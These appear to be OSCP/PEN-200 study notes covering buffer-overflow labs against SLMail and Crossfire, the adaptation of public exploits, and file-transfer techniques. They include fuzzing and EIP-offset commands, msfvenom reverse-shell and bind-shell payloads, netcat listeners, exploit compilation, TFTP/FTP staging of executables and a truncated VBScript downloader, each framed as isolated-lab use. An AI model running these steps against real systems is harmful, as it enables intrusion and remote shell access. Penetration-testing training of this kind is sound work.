### PWK-054 — Stack Overflow — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-054 #oscp/bok/fixing-exploits #oscp/stack-overflow [Summary commands](054%20-%20Stack%20Overflow%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Supporting lab depth for high-level buffer-overflow theory; debugger, offset, and payload values are course-build specific.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

This is a debugger GUI exercise, not a shell-command demonstration. In the isolated course binary, use **F7** to step into the copy and **F8** to step over; inspect the stack slot and EIP after return. The expected lab value is `0x41414141`, not a reusable address.


<a id="pwk-055"></a>
### PWK-055 — Windows Buffer Overflow — Source Review and Fuzzing

**Search tags:** #oscp/clip/pwk-055 #oscp/bok/fixing-exploits #oscp/windows-buffer-overflow [Summary commands](055%20-%20Windows%20Buffer%20Overflow%20%E2%80%94%20Source%20Review%20and%20Fuzzing.md#commands) · Detailed lesson

**BOK alignment:** Supporting lab depth for high-level buffer-overflow theory; debugger, offset, and payload values are course-build specific.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

The clip introduces source review, reverse engineering, and fuzzing but demonstrates no specific program, input format, tool, or command. There is no useful command to copy; choose a method based on source availability and known input points, and run malformed-input tests only in an authorized isolated lab.


<a id="pwk-056"></a>
### PWK-056 — Fuzzing — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-056 #oscp/bok/fixing-exploits #oscp/fuzzing [Summary commands](056%20-%20Fuzzing%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Supporting lab depth for high-level buffer-overflow theory; debugger, offset, and payload values are course-build specific.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

Use these source-backed examples at the matching workflow stage. Replace lab-specific values with authorized inputs; check tool restrictions before exam use.

### Sweep POP3 PASS lengths in the isolated SLMail lab

```bash
python3 "/home/kali/Documents/Obsidian Vault/OSCP Notes/PEN-200/07 - Windows BO Example/56 - Fuzzing/scripts/pwk-056-fuzz-lab.py" 192.0.2.50 --sweep 100 2900 200
```

Use this **isolated lab-only** command with the lab host substituted for `192.0.2.50`. `--sweep 100 2900 200` sends 100, 300, …, 2,900 `A` bytes to POP3/110; it is not an exam-tool recommendation. The helper’s “sent” output does not prove the target crashed—confirm that in Immunity.


<a id="pwk-057"></a>
### PWK-057 — Crash Replication — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-057 #oscp/bok/fixing-exploits #oscp/crash-replication [Summary commands](057%20-%20Crash%20Replication%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Supporting lab depth for high-level buffer-overflow theory; debugger, offset, and payload values are course-build specific.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

Use these source-backed examples at the matching workflow stage. Replace lab-specific values with authorized inputs; check tool restrictions before exam use.

### Replay one fixed 2,700-byte PASS value

```bash
python3 "/home/kali/Documents/Obsidian Vault/OSCP Notes/PEN-200/07 - Windows BO Example/57 - Crash Replication/scripts/pwk-057-replay-lab.py" 192.0.2.50 --length 2700
```

**Isolated lab only:** replace `192.0.2.50` with the lab host. The helper sends one 2,700-byte `A` buffer to POP3/110. Confirm the exception and EIP in Immunity; command output alone is not crash evidence. The length is specific to this SLMail build.


<a id="pwk-058"></a>
### PWK-058 — Controlling EIP — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-058 #oscp/bok/fixing-exploits #oscp/controlling-eip [Summary commands](058%20-%20Controlling%20EIP%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Supporting lab depth for high-level buffer-overflow theory; debugger, offset, and payload values are course-build specific.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

Use these source-backed examples at the matching workflow stage. Replace lab-specific values with authorized inputs; check tool restrictions before exam use.

### Generate, locate, and verify the pattern offset

```bash
msf-pattern_create -l 2700 > pattern.txt
python3 "/home/kali/Documents/Obsidian Vault/OSCP Notes/PEN-200/07 - Windows BO Example/58 - Controlling EIP/scripts/pwk-058-pattern-lab.py" 192.0.2.50 --pattern-file pattern.txt
msf-pattern_offset -q 0x39694438
python3 -c 'print("A"*2606 + "B"*4 + "C"*90, end="")' > marker.txt
python3 "/home/kali/Documents/Obsidian Vault/OSCP Notes/PEN-200/07 - Windows BO Example/58 - Controlling EIP/scripts/pwk-058-pattern-lab.py" 192.0.2.50 --pattern-file marker.txt
```

**Isolated lab only:** replace `192.0.2.50` with the SLMail host. The pattern, EIP value, offset 2606, and marker belong to this build; verify the marker in Immunity and do not transfer these values to another target or use them as exam answers.


<a id="pwk-059"></a>
### PWK-059 — Introducing Shellcode — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-059 #oscp/bok/fixing-exploits #oscp/introducing-shellcode [Summary commands](059%20-%20Introducing%20Shellcode%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Supporting lab depth for high-level buffer-overflow theory; debugger, offset, and payload values are course-build specific.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

Use these source-backed examples at the matching workflow stage. Replace lab-specific values with authorized inputs; check tool restrictions before exam use.

### Extend the controlled lab buffer to 3,500 bytes

```bash
python3 -c 'import sys; sys.stdout.buffer.write(b"A"*2606 + b"B"*4 + b"C"*(3500-2606-4))' > payload.bin
python3 "/home/kali/Documents/Obsidian Vault/OSCP Notes/PEN-200/07 - Windows BO Example/59 - Introducing Shellcode/scripts/pwk-059-pop3-buffer-lab.py" 192.0.2.50 --pattern-file payload.bin
```

This is **isolated lab only**; replace `192.0.2.50` with the SLMail host. The input preserves the lab’s offset/marker and adds trailing space. Verify EIP and ESP in Immunity; this command sends no shellcode. The accompanying `msfvenom` mention is context for a later lesson, not a command demonstrated here.


<a id="pwk-060"></a>
### PWK-060 — Bad Characters — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-060 #oscp/bok/fixing-exploits #oscp/bad-characters [Summary commands](060%20-%20Bad%20Characters%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Supporting lab depth for high-level buffer-overflow theory; debugger, offset, and payload values are course-build specific.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

Use these source-backed examples at the matching workflow stage. Replace lab-specific values with authorized inputs; check tool restrictions before exam use.

### Test byte handling through the isolated POP3 lab

```bash
python3 -c 'import sys; sys.stdout.buffer.write(bytes(range(1,256)))' > badchars.bin
python3 "/home/kali/Documents/Obsidian Vault/OSCP Notes/PEN-200/07 - Windows BO Example/60 - Bad Characters/scripts/pwk-060-pop3-badchars-lab.py" 192.0.2.50 --pattern-file badchars.bin
```

**Isolated lab only:** replace `192.0.2.50` with the SLMail host. This test sends bytes `01`–`FF`; it intentionally omits `00`, which terminates the vulnerable string-copy path. Confirm truncation/filtering in the debugger; the helper’s send message is not proof of which bytes reached memory.


<a id="pwk-061"></a>
### PWK-061 — Redirecting Execution — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-061 #oscp/bok/fixing-exploits #oscp/redirecting-execution [Summary commands](061%20-%20Redirecting%20Execution%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Supporting lab depth for high-level buffer-overflow theory; debugger, offset, and payload values are course-build specific.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

Use these source-backed examples at the matching workflow stage. Replace lab-specific values with authorized inputs; check tool restrictions before exam use.

### Replay the controlled buffer to compare registers in the lab

```bash
python3 -c 'import sys; sys.stdout.buffer.write(b"A"*2606 + b"B"*4 + b"C"*(3500-2606-4))' > payload.bin
python3 "/home/kali/Documents/Obsidian Vault/OSCP Notes/PEN-200/07 - Windows BO Example/61 - Redirecting Execution/scripts/pwk-061-pop3-state-lab.py" 192.0.2.50 --pattern-file payload.bin
```

The `B` marker tests EIP; trailing `C`s make the ESP-referenced buffer visible. This only recreates lab state and does not locate or execute a `JMP ESP` address. **Isolated lab only:** replace `192.0.2.50` with the SLMail host.


<a id="pwk-062"></a>
### PWK-062 — Introducing Mona — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-062 #oscp/bok/fixing-exploits #oscp/introducing-mona [Summary commands](062%20-%20Introducing%20Mona%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Supporting lab depth for high-level buffer-overflow theory; debugger, offset, and payload values are course-build specific.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

Use these source-backed examples at the matching workflow stage. Replace lab-specific values with authorized inputs; check tool restrictions before exam use.

### Mona module inventory and JMP ESP search (isolated SLmail lab)

```text
!mona modules
ruby /usr/share/metasploit-framework/tools/nasm_shell.rb
# At the NASM shell prompt, enter: JMP ESP  (expected opcode: FFE4)
!mona find -s "\xff\xe4" -m slmfc.dll
```

These are Immunity/Mona console commands, not Bash commands. Verify the returned candidate in the debugger. The module, address `0x5F4A358F`, and protections are specific to the course binary; Mona/Immunity are not named in the current Exam Guide.


<a id="pwk-063"></a>
### PWK-063 — Shellcode Payload — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-063 #oscp/bok/fixing-exploits #oscp/shellcode-payload [Summary commands](063%20-%20Shellcode%20Payload%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Supporting lab depth for high-level buffer-overflow theory; debugger, offset, and payload values are course-build specific.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

Use these source-backed examples at the matching workflow stage. Replace lab-specific values with authorized inputs; check tool restrictions before exam use.

### Generate the encoded Windows x86 lab payload

```bash
msfvenom -p windows/shell_reverse_tcp LHOST=192.0.2.100 LPORT=443 -f c -a x86 --platform windows -o shellcode.c
```

```bash
msfvenom -p windows/shell_reverse_tcp LHOST=192.0.2.100 LPORT=443 -f c -a x86 --platform windows -b "\x00\x0a\x0d" -e x86/shikata_ga_nai -o shellcode.c
```

Replace `192.0.2.100` with the authorized lab callback IP before generation. The byte list is only for this SLmail `PASS` path; the output size may differ with payload options/encoder version, so recalculate the padding instead of assuming 351 bytes.

### Listen for the lab callback

```bash
nc -lvnp 443
```

Start this on the callback host before triggering the lab exploit. Use only in the isolated lab; confirm the callback port is reachable and permitted.


<a id="pwk-064"></a>
### PWK-064 — Linux Buffer Overflow — Crossfire Lab Setup

**Search tags:** #oscp/clip/pwk-064 #oscp/bok/fixing-exploits #oscp/linux-buffer-overflow [Summary commands](064%20-%20Linux%20Buffer%20Overflow%20%E2%80%94%20Crossfire%20Lab%20Setup.md#commands) · Detailed lesson

**BOK alignment:** Supporting lab depth for high-level buffer-overflow theory; debugger, offset, and payload values are course-build specific.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

Use these source-backed examples at the matching workflow stage. Replace lab-specific values with authorized inputs; check tool restrictions before exam use.

### Check architecture and isolate the two lab ports

```bash
uname -a
sudo iptables -I INPUT 1 -p tcp --dport 13327 ! -i lo -j DROP
sudo iptables -I INPUT 1 -p tcp --dport 4444 ! -i lo -j DROP
sudo iptables -S INPUT
```

### Start the vulnerable service and run the local test

```bash
edb --run /usr/games/crossfire/bin/crossfire
python2 "/home/kali/Documents/Obsidian Vault/OSCP Notes/PEN-200/08 - Linux BO Example/64 - Overview/scripts/pwk-064-crossfire-crash.py"
```

### Remove the two lab-only firewall rules after stopping Crossfire

```bash
sudo iptables -D INPUT -p tcp --dport 13327 ! -i lo -j DROP
sudo iptables -D INPUT -p tcp --dport 4444 ! -i lo -j DROP
```

The firewall rules block non-loopback input to the two vulnerable lab ports; inspect the active rules and confirm Crossfire is local before testing. The Python 2 PoC targets `127.0.0.1:13327` and intentionally crashes the isolated service. These paths/commands are historical lab material, not exam instructions; delete only the matching rules you added.


<a id="pwk-065"></a>
### PWK-065 — Controlling EIP — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-065 #oscp/bok/fixing-exploits #oscp/controlling-eip [Summary commands](065%20-%20Controlling%20EIP%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Supporting lab depth for high-level buffer-overflow theory; debugger, offset, and payload values are course-build specific.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

Use these source-backed examples at the matching workflow stage. Replace lab-specific values with authorized inputs; check tool restrictions before exam use.

### Replay the measured Crossfire offset (loopback lab only)

```bash
python2 "/home/kali/Documents/Obsidian Vault/OSCP Notes/PEN-200/08 - Linux BO Example/65 - Controlling EIP/scripts/pwk-065-crossfire-eip-lab.py"
```

The clip assumes the offset is already measured; the command replays the `4368 A + 4 B + 7 C` marker test to `127.0.0.1:13327`. Run only with the isolated Crossfire lab service; the script intentionally triggers a crash.


<a id="pwk-066"></a>
### PWK-066 — Locating Space — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-066 #oscp/bok/fixing-exploits #oscp/locating-space [Summary commands](066%20-%20Locating%20Space%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Supporting lab depth for high-level buffer-overflow theory; debugger, offset, and payload values are course-build specific.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

This clip adds no new source command; it replays the previous Crossfire crash and inspects registers in EDB. To reproduce that exact register view in the isolated loopback lab, run the saved Python 2 helper:

```bash
python2 "/home/kali/Documents/Obsidian Vault/OSCP Notes/PEN-200/08 - Linux BO Example/66 - Locating Space/scripts/pwk-066-crossfire-register-lab.py"
```

The helper sends 4,379 `A`s to `127.0.0.1:13327`; inspect EAX/ESP in EDB. It intentionally triggers the vulnerable local service and is not an exam command.


<a id="pwk-067"></a>
### PWK-067 — First Stage Shellcode — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-067 #oscp/bok/fixing-exploits #oscp/first-stage-shellcode [Summary commands](067%20-%20First%20Stage%20Shellcode%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Supporting lab depth for high-level buffer-overflow theory; debugger, offset, and payload values are course-build specific.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

The video uses the NASM shell to translate the two instructions, then edits the Python 2 Crossfire PoC. The commands below reproduce that lab edit; **the clip does not run the modified PoC**, so no successful execution is claimed.

```bash
ruby /usr/share/metasploit-framework/tools/nasm_shell.rb
```

At the NASM prompt, enter `add eax,12` and `jmp eax`; expect `83C00C` and `FFE0`. The edited helper is available at:

```bash
python2 "/home/kali/Documents/Obsidian Vault/OSCP Notes/PEN-200/08 - Linux BO Example/67 - First Stage Shellcode/scripts/pwk-067-crossfire-first-stage-lab.py"
```

This sends the unverified first-stage buffer only to `127.0.0.1:13327`; use it solely with the isolated Crossfire lab, then inspect EIP/EAX/ESP in EDB.


<a id="pwk-068"></a>
### PWK-068 — Locating RET — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-068 #oscp/bok/fixing-exploits #oscp/locating-ret [Summary commands](068%20-%20Locating%20RET%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Supporting lab depth for high-level buffer-overflow theory; debugger, offset, and payload values are course-build specific.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

Use these source-backed examples at the matching workflow stage. Replace lab-specific values with authorized inputs; check tool restrictions before exam use.

### Start Crossfire and replay the loopback redirect (isolated lab only)

```bash
edb --run /usr/games/crossfire/bin/crossfire
python2 "/home/kali/Documents/Obsidian Vault/OSCP Notes/PEN-200/08 - Linux BO Example/68 - Locating RET/scripts/pwk-068-crossfire-ret-lab.py"
```

The saved helper sends the lab’s fixed return address and stage to `127.0.0.1:13327`; use only with the isolated course binary. EDB/Opcode Searcher is not named in the Exam Guide. The selected address is not portable.


<a id="pwk-069"></a>
### PWK-069 — Generating Shellcode — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-069 #oscp/bok/fixing-exploits #oscp/generating-shellcode [Summary commands](069%20-%20Generating%20Shellcode%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Supporting lab depth for high-level buffer-overflow theory; debugger, offset, and payload values are course-build specific.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

Use these source-backed examples at the matching workflow stage. Replace lab-specific values with authorized inputs; check tool restrictions before exam use.

### Generate the isolated Crossfire Linux x86 bind shell

```bash
msfvenom -p linux/x86/shell_bind_tcp LPORT=4444 -f c -b "\x00\x0a\x0d\x20" --platform linux -a x86 -e x86/shikata_ga_nai -o shellcode.c
```

The helper requires the generated bytes to be pasted into its `SHELLCODE` value before it runs. The video reports 105 bytes, so the lab’s A padding is 4,263 bytes; if your generated output differs, use `4368 - (actual byte count)` instead. The bad-byte list and listener port are specific to Crossfire.

### Verify the bind listener and shell in the local lab

```bash
ss -ltnp 'sport = :4444'
python2 "/home/kali/Documents/Obsidian Vault/OSCP Notes/PEN-200/08 - Linux BO Example/69 - Generating Shellcode/scripts/pwk-069-crossfire-shellcode-lab.py"
nc -nv 127.0.0.1 4444
# after the connection opens, enter:
id
```

The helper sends only to loopback Crossfire/13327. Run this sequence only in the isolated course VM. The listener check should be empty before the exploit and show TCP/4444 listening afterward; `id` verifies the shell identity. Current Exam Guide permits `msfvenom`, but this legacy lab exploit and values are not exam instructions.


<a id="pwk-073"></a>
### PWK-073 — Fixing Exploits 1 — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-073 #oscp/bok/fixing-exploits #oscp/fixing-exploits-1 [Summary commands](073%20-%20Fixing%20Exploits%201%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for reviewing, cross-compiling, and adapting a verified exploit.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

# Isolated SLmail lab only: build the modified exploit and inspect its format.
```bash
gcc 643-fixed.c -o slmail-Linux
file slmail-Linux

# In a separate terminal, listen on the payload's configured callback port.
nc -lvnp 443

# Run once against the isolated SLmail lab after configuring target/callback.
./slmail-Linux
```

- `gcc 643-fixed.c -o slmail-Linux` builds the edited source; `file slmail-Linux` should identify the intended Linux ELF architecture. The course binary is 32-bit Intel 80386.
- `nc -lvnp 443` listens for the lab payload’s reverse connection; configure the payload with the reachable Kali address and matching port.
- `./slmail-Linux` targets the course SLmail lab only. Do not run it against an exam target or other system without confirming authorization and applicable rules.
- The source comment’s `msfpayload | msfencode` syntax is obsolete. If payload generation is needed, use current `msfvenom` syntax where permitted, then recalculate lengths and bad-byte handling; see the global appendix.


<a id="pwk-074"></a>
### PWK-074 — Fixing Exploits 2 — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-074 #oscp/bok/fixing-exploits #oscp/fixing-exploits-2 [Summary commands](074%20-%20Fixing%20Exploits%202%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for reviewing, cross-compiling, and adapting a verified exploit.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

PWK 74 focuses on source inspection; these read-only commands help identify the Windows-specific assumptions before building. The historical `apt-get install mingw32` package name is not a reliable current Kali installation command; see [PWK 75 — Cross-Compiling](075%20-%20Cross-Compiling%20—%20OSCP%20Study%20Summary.md) for a current compiler example.

```bash
# Inspect headers, Winsock calls, shellcode, and the target-specific values.
grep -nE '#include|socket|connect|bind|listen|shellcode|return|retaddr' 646.c
sed -n '1,220p' 646.c
```


<a id="pwk-075"></a>
### PWK-075 — Cross-Compiling — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-075 #oscp/bok/fixing-exploits #oscp/cross-compiling [Summary commands](075%20-%20Cross-Compiling%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for reviewing, cross-compiling, and adapting a verified exploit.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

```bash
# Current MinGW-w64 example for a 32-bit Windows target; requires the
# compiler to be installed. Source and output names are local examples.
i686-w64-mingw32-gcc 646-fixed.c -lws2_32 -o slmail-windows.exe
file slmail-windows.exe

# Isolated SLmail lab only: run locally with Wine if the lab workflow needs it.
# Start this listener in another terminal before launching the reverse-shell lab exploit.
nc -lvnp 443
wine slmail-windows.exe 192.0.2.18
```

- `-lws2_32` links Winsock; `file` should report a PE executable matching the target architecture. Review warnings even when compilation succeeds.
- The compiler command uses a Windows-targeted lab source; SLmail, its address, output name, and exploit contents are not general-purpose exam values.
- Wine execution and exploit testing are supplemental lab steps. Use only within the authorized lab and check current exam rules before using any tool or exploit technique.


## Locating Public Exploits

**Exam area:** `#oscp/bok/locating-public-exploits`. Partial support for exploit research and source review; a product/version match is only a lead.

<a id="pwk-070"></a>
### PWK-070 — Using Public Exploits — Inspect Before Execution

**Search tags:** #oscp/clip/pwk-070 #oscp/bok/locating-public-exploits #oscp/exploit-safety [Summary commands](070%20-%20Using%20Public%20Exploits%20%E2%80%94%20Inspect%20Before%20Execution.md#commands) · Detailed lesson

**BOK alignment:** Partial support for exploit research and source review; a product/version match is only a lead.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

Use these source-backed examples at the matching workflow stage. Replace lab-specific values with authorized inputs; check tool restrictions before exam use.

### Inspect the source and render escaped payload as text only

```bash
sed -n '1,240p' openssh-53p1-remote-root.c
sha256sum openssh-53p1-remote-root.c fake-payload.txt
printf '%b\n' "$(tr -d '\n' < fake-payload.txt)"
```

Read the source file itself with `less openssh-53p1-remote-root.c` before reviewing the payload. These are the local sample names from the video; use the downloaded/copied files being examined. The fixed `printf '%b\n'` decodes `\\xNN` escapes for display only. Never pipe output to a shell, `eval`, or another interpreter. The destructive payload is intentionally not reproduced as an executable command.


<a id="pwk-071"></a>
### PWK-071 — Finding Exploits — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-071 #oscp/bok/locating-public-exploits #oscp/finding-exploits [Summary commands](071%20-%20Finding%20Exploits%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for exploit research and source review; a product/version match is only a lead.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

This lesson is browser-based vulnerability research. Search by the target’s observed vendor, product, version, or CVE, then verify the advisory and source. Use [PWK 72 — Exploit-DB](072%20-%20Exploit-DB%20—%20OSCP%20Study%20Summary.md) for local SearchSploit commands; do not turn a broad archive listing into an exploit attempt.


<a id="pwk-072"></a>
### PWK-072 — Exploit-DB — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-072 #oscp/bok/locating-public-exploits #oscp/exploit-db [Summary commands](072%20-%20Exploit-DB%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for exploit research and source review; a product/version match is only a lead.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

```bash
# Search local Exploit-DB for the course-lab product. Replace with a product
# or version observed during authorized enumeration.
searchsploit slmail

# Video's historical Kali path and EDB candidates; copy only if present in
# the installed local Exploit-DB tree.
cp /usr/share/exploitdb/platforms/windows/remote/{643.c,646.c} .

# Inspect a candidate without executing it; read further lines if needed.
sed -n '1,240p' 643.c
```

- `searchsploit slmail` is a lab example; substitute an observed product/version.
- The copy command reflects the lesson’s Kali archive path and historical EDB IDs. If paths differ, locate the installed file with `searchsploit -p <EDB-ID>` and confirm installed syntax with `searchsploit -h`.
- Running an exploit is a separate, potentially service-disrupting action; test in a matching isolated lab and follow current exam rules.


<a id="pwk-137"></a>
### PWK-137 — Simulated Pentest — Validate a SQLiteManager Exploit Candidate

**Search tags:** #oscp/clip/pwk-137 #oscp/bok/locating-public-exploits #oscp/vulnerability-assessment [Summary commands](137%20-%20Simulated%20Pentest%20%E2%80%94%20Validate%20a%20SQLiteManager%20Exploit%20Candidate.md#commands) · Detailed lesson

**BOK alignment:** Partial exploit validation/exploitation in a retired training scenario.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

Search locally installed Exploit-DB entries by product title, then inspect the candidate's requirements:

```bash
searchsploit -t 'SQLiteManager'
```

This finds possible references; it does not confirm SQLiteManager 1.2.4 is vulnerable. Compare affected versions, code path, and HTTP authentication support before adapting or testing any exploit. The course host is fictitious.


<a id="pwk-138"></a>
### PWK-138 — Simulated Pentest — Validate a Web Exploit Foothold

**Search tags:** #oscp/clip/pwk-138 #oscp/bok/locating-public-exploits #oscp/exploitation [Summary commands](138%20-%20Simulated%20Pentest%20%E2%80%94%20Validate%20a%20Web%20Exploit%20Foothold.md#commands) · Detailed lesson

**BOK alignment:** Partial exploit validation/exploitation in a retired training scenario.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

```bash
nc -lvnp 443
```

`-l` listens, `-v` prints connection details, `-n` skips name lookups, and `-p` selects port 443. A connection notice is not proof of root. In the returned Linux shell, verify identity and optionally improve interactivity:

```bash
id
hostname
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

The clip uses a Python PTY; use the installed Python version. PTY spawning changes terminal interaction only, not privileges.


## Living off the Land and File Transfer

**Exam area:** `#oscp/bok/information-gathering/active`. Adjacent, partial Living off the Land examples; file transfer is not a standalone current BOK objective.

<a id="pwk-076"></a>
### PWK-076 — File Transfers — Limited Shell Constraints

**Search tags:** #oscp/clip/pwk-076 #oscp/bok/information-gathering/active #oscp/file-transfer [Summary commands](076%20-%20File%20Transfers%20%E2%80%94%20Limited%20Shell%20Constraints.md#commands) · Detailed lesson

**BOK alignment:** Adjacent, partial Living off the Land examples; file transfer is not a standalone current BOK objective.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

These are supplemental availability checks; the clip demonstrates why interactive FTP can stall but does not show a completed transfer command.

```bash
# Unix-like target: report which non-interactive download tools are installed.
command -v curl wget

# Windows Command Prompt: check whether curl is available.
where curl
```

Do not run `ftp` interactively through a basic redirected shell. Choose a transfer command only after confirming the target tool, network path, and destination; see the linked file-transfer lesson for methods by platform.


<a id="pwk-077"></a>
### PWK-077 — TFTP Transfers — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-077 #oscp/bok/information-gathering/active #oscp/tftp-transfers [Summary commands](077%20-%20TFTP%20Transfers%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Adjacent, partial Living off the Land examples; file transfer is not a standalone current BOK objective.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

```bash
# Kali lab server: stage only the needed file, then serve this directory on UDP/69.
mkdir -p /tmp/tftp-root
cp /usr/share/windows-binaries/nc.exe /tmp/tftp-root/
sudo atftpd --daemon --port 69 /tmp/tftp-root
```

On the authorized Windows lab target:

```cmd
tftp -i 192.0.2.10 GET nc.exe
dir nc.exe
```

Replace `192.0.2.10` with the Kali lab address. `nc.exe` and the legacy Kali source path are lesson examples; confirm the file exists and stage only approved content. TFTP is unauthenticated and unencrypted, so do not expose this server to untrusted networks.


<a id="pwk-078"></a>
### PWK-078 — FTP Transfers — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-078 #oscp/bok/information-gathering/active #oscp/ftp-transfers [Summary commands](078%20-%20FTP%20Transfers%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Adjacent, partial Living off the Land examples; file transfer is not a standalone current BOK objective.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

Create `ftp.txt` on the authorized Windows lab target with the server-specific values. In the isolated lesson lab, its contents are:

```text
open 192.0.2.10
offsec
lab
bin
GET evil.exe
bye
```

Then run:

```cmd
ftp -s:ftp.txt
dir evil.exe
```

Replace `192.0.2.10` with the authorized lab server address and use approved credentials; `offsec`/`lab` are example-only values and must not be reused. The file stores credentials in plaintext.


<a id="pwk-079"></a>
### PWK-079 — VBScript Transfers — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-079 #oscp/bok/information-gathering/active #oscp/vbscript-transfers [Summary commands](079%20-%20VBScript%20Transfers%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Adjacent, partial Living off the Land examples; file transfer is not a standalone current BOK objective.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

Save this script as `wget.vbs` on the authorized Windows lab target. It follows the lesson’s HTTP COM fallback sequence and overwrites the destination file:

```vbscript
strURL = WScript.Arguments.Item(0)
strFile = WScript.Arguments.Item(1)

Dim http, stream
Set http = Nothing
On Error Resume Next
Set http = CreateObject("WinHttp.WinHttpRequest.5.1")
If http Is Nothing Then Set http = CreateObject("WinHttp.WinHttpRequest")
If http Is Nothing Then Set http = CreateObject("MSXML2.ServerXMLHTTP")
If http Is Nothing Then Set http = CreateObject("Microsoft.XMLHTTP")
On Error GoTo 0
